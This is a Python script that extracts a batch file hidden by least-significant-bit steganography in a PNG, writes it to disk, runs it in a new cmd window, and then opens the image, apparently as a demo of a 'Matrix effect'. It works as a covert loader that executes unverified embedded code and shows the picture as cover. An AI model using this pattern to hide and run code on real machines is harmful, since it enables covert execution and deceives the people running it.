import os
import subprocess
from PIL import Image

def decode_and_run_matrix(image_path):
    # Open the image and decode the batch file content
    img = Image.open(image_path)
    img = img.convert('RGB')
    pixels = list(img.getdata())

    binary_data = ""
    for pixel in pixels:
        for channel in pixel:
            binary_data += str(channel & 1)

    # Break the binary data into 8-bit chunks
    bytes_list = [binary_data[i:i+8] for i in range(0, len(binary_data), 8)]

    # Extract the decoded text (batch file content)
    extracted_text = ""
    for byte in bytes_list:
        if byte == '11111110':  # End delimiter
            break
        extracted_text += chr(int(byte, 2))

    # Print the extracted batch file content directly to the terminal
    print("\n[+] Decoded Batch Script Content:\n")
    print("-" * 40)
    print(extracted_text)
    print("-" * 40)

    # Save the extracted text to a .bat file (temporary)
    bat_filename = "extracted_script.bat"
    with open(bat_filename, "w") as bat_file:
        bat_file.write(extracted_text)

    # Run the batch file in a new terminal window
    print("[*] Running Matrix Effect in a new terminal...")
    try:
        subprocess.Popen(["start", "cmd", "/K", bat_filename], shell=True)
    except Exception as e:
        print(f"[!] Failed to execute the script in a new terminal: {e}")

    # Open the image in the default viewer
    print("[*] Opening the image...")
    try:
        os.startfile(image_path)
    except Exception as e:
        print(f"[!] Failed to open image: {e}")

# USAGE
if __name__ == "__main__":
    decode_and_run_matrix("encoded.png")
